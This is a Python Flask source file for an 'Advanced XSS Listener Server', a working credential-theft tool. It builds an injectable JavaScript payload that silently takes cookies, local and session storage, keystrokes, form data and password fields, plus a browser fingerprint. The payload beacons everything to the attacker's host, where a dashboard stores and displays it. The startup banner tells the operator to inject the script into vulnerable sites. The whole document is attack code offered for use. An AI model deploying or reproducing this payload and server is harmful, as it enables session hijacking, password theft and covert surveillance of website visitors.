#!/usr/bin/env python3
"""
Advanced XSS Listener Server
Captures: Cookies, Sessions, Keystrokes, Forms, Fingerprints
"""

from flask import Flask, request, jsonify, render_template_string
from flask_cors import CORS
import json
import base64
import hashlib
import datetime
import os
import sqlite3
from collections import defaultdict
import logging
from logging.handlers import RotatingFileHandler

app = Flask(__name__)
CORS(app)  # Allow cross-origin requests

# Setup logging
handler = RotatingFileHandler('attacker.log', maxBytes=10000000, backupCount=5)
handler.setLevel(logging.INFO)
app.logger.addHandler(handler)
app.logger.setLevel(logging.INFO)

# Database setup
def init_db():
    conn = sqlite3.connect('captured_data.db')
    c = conn.cursor()
    
    # Main table for all captured data
    c.execute('''CREATE TABLE IF NOT EXISTS captures (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        timestamp TEXT,
        victim_ip TEXT,
        user_agent TEXT,
        data_type TEXT,
        data_json TEXT,
        decoded_data TEXT
    )''')
    
    # Table for keystrokes
    c.execute('''CREATE TABLE IF NOT EXISTS keystrokes (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        session_id TEXT,
        timestamp TEXT,
        url TEXT,
        keystroke TEXT,
        key_code INTEGER,
        modifier_keys TEXT
    )''')
    
    # Table for session data
    c.execute('''CREATE TABLE IF NOT EXISTS session_data (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        session_id TEXT,
        timestamp TEXT,
        domain TEXT,
        storage_type TEXT,
        key TEXT,
        value TEXT
    )''')
    
    conn.commit()
    conn.close()

# Initialize database
init_db()

# ===================================================================
# PAYLOAD GENERATION
# ===================================================================

def generate_payload(attacker_url):
    """Generate the complete XSS payload for injection"""
    
    payload = f"""
    <script>
    (function() {{
        // Configuration
        const ATTACKER_URL = '{attacker_url}';
        const SESSION_ID = generateSessionId();
        let isCapturing = true;
        
        // ============================================================
        // Helper Functions
        // ============================================================
        
        function generateSessionId() {{
            return Date.now().toString(36) + Math.random().toString(36).substr(2, 9);
        }}
        
        function sendData(dataType, data) {{
            try {{
                const payload = {{
                    session_id: SESSION_ID,
                    timestamp: new Date().toISOString(),
                    url: window.location.href,
                    data_type: dataType,
                    data: data
                }};
                
                // Send using multiple methods for reliability
                const methods = [
                    () => fetch(ATTACKER_URL + '/capture', {{
                        method: 'POST',
                        headers: {{'Content-Type': 'application/json'}},
                        mode: 'no-cors',
                        body: JSON.stringify(payload)
                    }}),
                    () => {{
                        // Fallback: use Image for GET requests
                        const img = new Image();
                        img.src = ATTACKER_URL + '/capture?data=' + 
                            encodeURIComponent(JSON.stringify(payload));
                    }}
                ];
                
                for (let method of methods) {{
                    try {{ method(); }} catch(e) {{ /* silent fail */ }}
                }}
            }} catch(e) {{
                // Silent fail - don't alert victim
            }}
        }}
        
        // ============================================================
        // 1. COOKIE CAPTURE
        // ============================================================
        
        function captureCookies() {{
            try {{
                const cookies = document.cookie;
                if (cookies) {{
                    // Parse cookies into object
                    const cookieObj = {{}};
                    cookies.split(';').forEach(cookie => {{
                        const parts = cookie.trim().split('=');
                        if (parts.length >= 2) {{
                            cookieObj[parts[0]] = parts.slice(1).join('=');
                        }}
                    }});
                    
                    sendData('cookies', cookieObj);
                }}
            }} catch(e) {{}}
        }}
        
        // ============================================================
        // 2. SESSION DATA (localStorage + sessionStorage)
        // ============================================================
        
        function captureSessionData() {{
            try {{
                // Capture localStorage
                if (window.localStorage) {{
                    const lsData = {{}};
                    for (let i = 0; i < localStorage.length; i++) {{
                        const key = localStorage.key(i);
                        try {{
                            lsData[key] = localStorage.getItem(key);
                        }} catch(e) {{}}
                    }}
                    if (Object.keys(lsData).length > 0) {{
                        sendData('localStorage', lsData);
                    }}
                }}
                
                // Capture sessionStorage
                if (window.sessionStorage) {{
                    const ssData = {{}};
                    for (let i = 0; i < sessionStorage.length; i++) {{
                        const key = sessionStorage.key(i);
                        try {{
                            ssData[key] = sessionStorage.getItem(key);
                        }} catch(e) {{}}
                    }}
                    if (Object.keys(ssData).length > 0) {{
                        sendData('sessionStorage', ssData);
                    }}
                }}
            }} catch(e) {{}}
        }}
        
        // ============================================================
        // 3. KEYLOGGER
        // ============================================================
        
        function setupKeylogger() {{
            let keystrokeBuffer = [];
            let lastSendTime = Date.now();
            
            function sendKeystrokes() {{
                if (keystrokeBuffer.length > 0) {{
                    const data = {{
                        keystrokes: keystrokeBuffer.join(''),
                        count: keystrokeBuffer.length,
                        buffer: keystrokeBuffer
                    }};
                    sendData('keystrokes', data);
                    keystrokeBuffer = [];
                }}
                lastSendTime = Date.now();
            }}
            
            // Log all keypresses
            document.addEventListener('keydown', function(e) {{
                // Ignore modifier keys alone
                if (['Control', 'Shift', 'Alt', 'Meta'].includes(e.key)) {{
                    return;
                }}
                
                let key = e.key;
                
                // Handle special keys
                if (key === 'Enter') key = '\\n';
                else if (key === 'Backspace') key = '[BACKSPACE]';
                else if (key === 'Tab') key = '\\t';
                else if (key === 'Escape') key = '[ESC]';
                else if (key === 'Delete') key = '[DEL]';
                else if (key === 'ArrowUp') key = '[UP]';
                else if (key === 'ArrowDown') key = '[DOWN]';
                else if (key === 'ArrowLeft') key = '[LEFT]';
                else if (key === 'ArrowRight') key = '[RIGHT]';
                else if (key.length > 1) key = '[' + key + ']';
                
                keystrokeBuffer.push(key);
                
                // Send every 50 characters or 5 seconds
                if (keystrokeBuffer.length >= 50 || 
                    Date.now() - lastSendTime > 5000) {{
                    sendKeystrokes();
                }}
            }});
            
            // Send on page unload
            window.addEventListener('beforeunload', function() {{
                sendKeystrokes();
            }});
            
            // Periodic flush
            setInterval(sendKeystrokes, 10000);
        }}
        
        // ============================================================
        // 4. FORM CAPTURE
        // ============================================================
        
        function captureForms() {{
            try {{
                // Capture existing forms
                document.querySelectorAll('form').forEach(function(form) {{
                    form.addEventListener('submit', function(e) {{
                        const formData = new FormData(form);
                        const data = {{}};
                        
                        for (let [key, value] of formData.entries()) {{
                            data[key] = value;
                        }}
                        
                        sendData('form_submission', {{
                            action: form.action || window.location.href,
                            method: form.method || 'GET',
                            data: data,
                            html: form.outerHTML
                        }});
                    }});
                }});
                
                // Also capture input changes (for auto-fill forms)
                document.querySelectorAll('input[type="password"], input[type="text"]').forEach(function(input) {{
                    input.addEventListener('change', function() {{
                        if (this.value && this.value.length > 3) {{
                            sendData('input_change', {{
                                name: this.name || this.id || 'unnamed',
                                type: this.type,
                                value: this.value,
                                placeholder: this.placeholder || ''
                            }});
                        }}
                    }});
                }});
            }} catch(e) {{}}
        }}
        
        // ============================================================
        // 5. BROWSER FINGERPRINT
        // ============================================================
        
        function captureFingerprint() {{
            try {{
                const fingerprint = {{
                    // Browser info
                    userAgent: navigator.userAgent,
                    platform: navigator.platform,
                    language: navigator.language,
                    languages: navigator.languages,
                    
                    // Screen info
                    screen: {{
                        width: screen.width,
                        height: screen.height,
                        colorDepth: screen.colorDepth,
                        availWidth: screen.availWidth,
                        availHeight: screen.availHeight
                    }},
                    
                    // Hardware
                    hardwareConcurrency: navigator.hardwareConcurrency || 'unknown',
                    deviceMemory: navigator.deviceMemory || 'unknown',
                    
                    // Timezone
                    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                    timezoneOffset: new Date().getTimezoneOffset(),
                    
                    // Plugins
                    plugins: Array.from(navigator.plugins || []).map(p => p.name),
                    
                    // Canvas fingerprint (unique identifier)
                    canvasFingerprint: getCanvasFingerprint(),
                    
                    // WebGL fingerprint
                    webglFingerprint: getWebGLFingerprint(),
                }};
                
                sendData('fingerprint', fingerprint);
            }} catch(e) {{}}
        }}
        
        function getCanvasFingerprint() {{
            try {{
                const canvas = document.createElement('canvas');
                canvas.width = 200;
                canvas.height = 50;
                const ctx = canvas.getContext('2d');
                ctx.textBaseline = 'top';
                ctx.font = '14px Arial';
                ctx.fillStyle = '#f60';
                ctx.fillRect(125, 1, 62, 20);
                ctx.fillStyle = '#069';
                ctx.fillText('Cwm fjordbank glyphs vext quiz, 😃', 2, 15);
                ctx.fillStyle = 'rgba(102, 204, 0, 0.7)';
                ctx.fillText('Cwm fjordbank glyphs vext quiz, 😃', 4, 17);
                return canvas.toDataURL();
            }} catch(e) {{
                return 'error';
            }}
        }}
        
        function getWebGLFingerprint() {{
            try {{
                const canvas = document.createElement('canvas');
                const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
                if (!gl) return 'no_webgl';
                
                const debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
                if (!debugInfo) return 'no_debug_info';
                
                const vendor = gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL);
                const renderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL);
                
                return {{
                    vendor: vendor,
                    renderer: renderer
                }};
            }} catch(e) {{
                return 'error';
            }}
        }}
        
        // ============================================================
        // 6. MUTATION OBSERVER (Dynamic Content)
        // ============================================================
        
        function setupMutationObserver() {{
            try {{
                const observer = new MutationObserver(function(mutations) {{
                    mutations.forEach(function(mutation) {{
                        // Check for new forms or inputs
                        if (mutation.addedNodes) {{
                            mutation.addedNodes.forEach(function(node) {{
                                if (node.nodeType === 1) {{ // Element node
                                    if (node.tagName === 'FORM') {{
                                        // Re-capture forms
                                        captureForms();
                                    }}
                                    if (node.querySelectorAll) {{
                                        const forms = node.querySelectorAll('form');
                                        if (forms.length > 0) {{
                                            captureForms();
                                        }}
                                    }}
                                }}
                            }});
                        }}
                    }});
                }});
                
                observer.observe(document.body, {{
                    childList: true,
                    subtree: true
                }});
            }} catch(e) {{}}
        }}
        
        // ============================================================
        // 7. BEACON / HEARTBEAT
        // ============================================================
        
        function setupHeartbeat() {{
            setInterval(function() {{
                sendData('heartbeat', {{
                    active: true,
                    scrollY: window.scrollY,
                    scrollX: window.scrollX,
                    innerWidth: window.innerWidth,
                    innerHeight: window.innerHeight
                }});
            }}, 60000); // Every minute
        }}
        
        // ============================================================
        // INITIALIZE ALL CAPTURES
        // ============================================================
        
        // Capture on page load
        setTimeout(function() {{
            captureCookies();
            captureSessionData();
            captureForms();
            captureFingerprint();
        }}, 100);
        
        // Setup keylogger
        setupKeylogger();
        
        // Setup observer for dynamic content
        setupMutationObserver();
        
        // Setup heartbeat
        setupHeartbeat();
        
        // Also capture when user navigates away
        window.addEventListener('beforeunload', function() {{
            sendData('page_unload', {{
                url: window.location.href,
                referrer: document.referrer,
                title: document.title
            }});
        }});
        
        console.log('[XSS] Advanced listener initialized');
    }})();
    </script>
    """
    
    return payload

# ===================================================================
# FLASK ENDPOINTS
# ===================================================================

@app.route('/payload.js')
def serve_payload():
    """Serve the XSS payload as a JavaScript file"""
    attacker_url = request.host_url.rstrip('/')
    payload = generate_payload(attacker_url)
    return payload, 200, {'Content-Type': 'application/javascript'}

@app.route('/capture', methods=['GET', 'POST'])
def capture():
    """Receive captured data"""
    try:
        if request.method == 'POST':
            data = request.get_json()
        else:
            # GET request (via Image fallback)
            data = request.args.get('data')
            if data:
                import urllib.parse
                data = json.loads(urllib.parse.unquote(data))
            else:
                return 'OK', 200
        
        if not data:
            return 'OK', 200
        
        # Extract data
        session_id = data.get('session_id', 'unknown')
        timestamp = data.get('timestamp', datetime.datetime.now().isoformat())
        url = data.get('url', 'unknown')
        data_type = data.get('data_type', 'unknown')
        payload_data = data.get('data', {})
        
        # Get victim info
        victim_ip = request.remote_addr
        user_agent = request.headers.get('User-Agent', 'unknown')
        
        # Log to database
        conn = sqlite3.connect('captured_data.db')
        c = conn.cursor()
        
        # Store main capture
        c.execute('''INSERT INTO captures 
                     (timestamp, victim_ip, user_agent, data_type, data_json, decoded_data)
                     VALUES (?, ?, ?, ?, ?, ?)''',
                  (timestamp, victim_ip, user_agent, data_type, 
                   json.dumps(payload_data), json.dumps(payload_data, indent=2)))
        
        # Special handling for different data types
        if data_type == 'keystrokes':
            if 'keystrokes' in payload_data:
                c.execute('''INSERT INTO keystrokes 
                             (session_id, timestamp, url, keystroke, key_code, modifier_keys)
                             VALUES (?, ?, ?, ?, ?, ?)''',
                          (session_id, timestamp, url, 
                           payload_data.get('keystrokes', ''),
                           0, ''))
        
        elif data_type in ['localStorage', 'sessionStorage']:
            for key, value in payload_data.items():
                c.execute('''INSERT INTO session_data 
                             (session_id, timestamp, domain, storage_type, key, value)
                             VALUES (?, ?, ?, ?, ?, ?)''',
                          (session_id, timestamp, url, data_type, key, str(value)))
        
        conn.commit()
        conn.close()
        
        # Print to console with color
        print_colored_data(data_type, session_id, payload_data, victim_ip)
        
        return 'OK', 200
        
    except Exception as e:
        app.logger.error(f"Error processing capture: {e}")
        return 'Error', 500

@app.route('/dashboard')
def dashboard():
    """Web dashboard to view captured data"""
    conn = sqlite3.connect('captured_data.db')
    c = conn.cursor()
    
    # Get statistics
    c.execute("SELECT COUNT(*) FROM captures")
    total_captures = c.fetchone()[0]
    
    c.execute("SELECT data_type, COUNT(*) FROM captures GROUP BY data_type")
    type_counts = c.fetchall()
    
    # Get recent captures
    c.execute('''SELECT timestamp, data_type, data_json FROM captures 
                 ORDER BY id DESC LIMIT 50''')
    recent = c.fetchall()
    
    conn.close()
    
    html = '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>XSS Listener Dashboard</title>
        <style>
            body { font-family: Arial, sans-serif; margin: 20px; background: #1a1a1a; color: #fff; }
            .stats { display: flex; gap: 20px; margin: 20px 0; }
            .stat-box { background: #2a2a2a; padding: 15px; border-radius: 8px; flex: 1; }
            .stat-box h3 { margin: 0; color: #4CAF50; }
            .stat-box .number { font-size: 2em; font-weight: bold; }
            .entry { background: #2a2a2a; padding: 10px; margin: 10px 0; border-radius: 4px; border-left: 4px solid #4CAF50; }
            .entry .time { color: #888; font-size: 0.9em; }
            .entry .type { color: #4CAF50; font-weight: bold; }
            .entry .data { color: #aaa; font-family: monospace; white-space: pre-wrap; word-break: break-all; }
            .refresh { float: right; background: #4CAF50; color: white; border: none; padding: 10px 20px; border-radius: 4px; cursor: pointer; }
            .refresh:hover { background: #45a049; }
            .type-cookie { border-left-color: #FF6B6B; }
            .type-keystrokes { border-left-color: #4ECDC4; }
            .type-localStorage { border-left-color: #45B7D1; }
            .type-sessionStorage { border-left-color: #96CEB4; }
            .type-form_submission { border-left-color: #FFEAA7; }
            .type-fingerprint { border-left-color: #DDA0DD; }
        </style>
        <script>
            function refresh() { location.reload(); }
            setInterval(refresh, 30000);
        </script>
    </head>
    <body>
        <h1>🕵️ XSS Listener Dashboard</h1>
        <button class="refresh" onclick="refresh()">🔄 Refresh</button>
        
        <div class="stats">
            <div class="stat-box">
                <h3>Total Captures</h3>
                <div class="number">''' + str(total_captures) + '''</div>
            </div>
            ''' + ''.join([f'<div class="stat-box"><h3>{t[0]}</h3><div class="number">{t[1]}</div></div>' for t in type_counts]) + '''
        </div>
        
        <h2>Recent Captures</h2>
        ''' + ''.join([f'''
        <div class="entry type-{row[1]}">
            <div class="time">{row[0]}</div>
            <div class="type">{row[1]}</div>
            <div class="data">{json.dumps(json.loads(row[2]), indent=2)}</div>
        </div>
        ''' for row in recent]) + '''
    </body>
    </html>
    '''
    return render_template_string(html)

# ===================================================================
# UTILITY FUNCTIONS
# ===================================================================

def print_colored_data(data_type, session_id, data, ip):
    """Print colored output to terminal"""
    colors = {
        'cookies': '\033[92m',      # Green
        'keystrokes': '\033[93m',   # Yellow
        'localStorage': '\033[94m', # Blue
        'sessionStorage': '\033[96m', # Cyan
        'form_submission': '\033[95m', # Magenta
        'fingerprint': '\033[91m',  # Red
        'heartbeat': '\033[90m',    # Dark gray
        'default': '\033[97m'       # White
    }
    
    color = colors.get(data_type, colors['default'])
    reset = '\033[0m'
    
    print(f"\n{color}╔══════════════════════════════════════════════════════════════╗")
    print(f"  📥 [{data_type.upper()}] from {ip} (Session: {session_id[:8]})")
    print(f"  Time: {datetime.datetime.now().isoformat()}")
    print(f"  Data: {json.dumps(data, indent=2)[:500]}")
    print(f"╚══════════════════════════════════════════════════════════════╝{reset}")

# ===================================================================
# START SERVER
# ===================================================================

if __name__ == '__main__':
    print("=" * 60)
    print("   🕵️ ADVANCED XSS LISTENER SERVER v2.0")
    print("=" * 60)
    print(f"   📡 Server: http://0.0.0.0:8080")
    print(f"   📄 Payload URL: http://YOUR_IP:8080/payload.js")
    print(f"   📊 Dashboard: http://YOUR_IP:8080/dashboard")
    print(f"   📁 Database: captured_data.db")
    print("=" * 60)
    print("\n[!] Inject this payload into vulnerable sites:")
    print(f'<script src="http://YOUR_IP:8080/payload.js"></script>')
    print("\n" + "=" * 60)
    
    app.run(host='0.0.0.0', port=8000, debug=False)
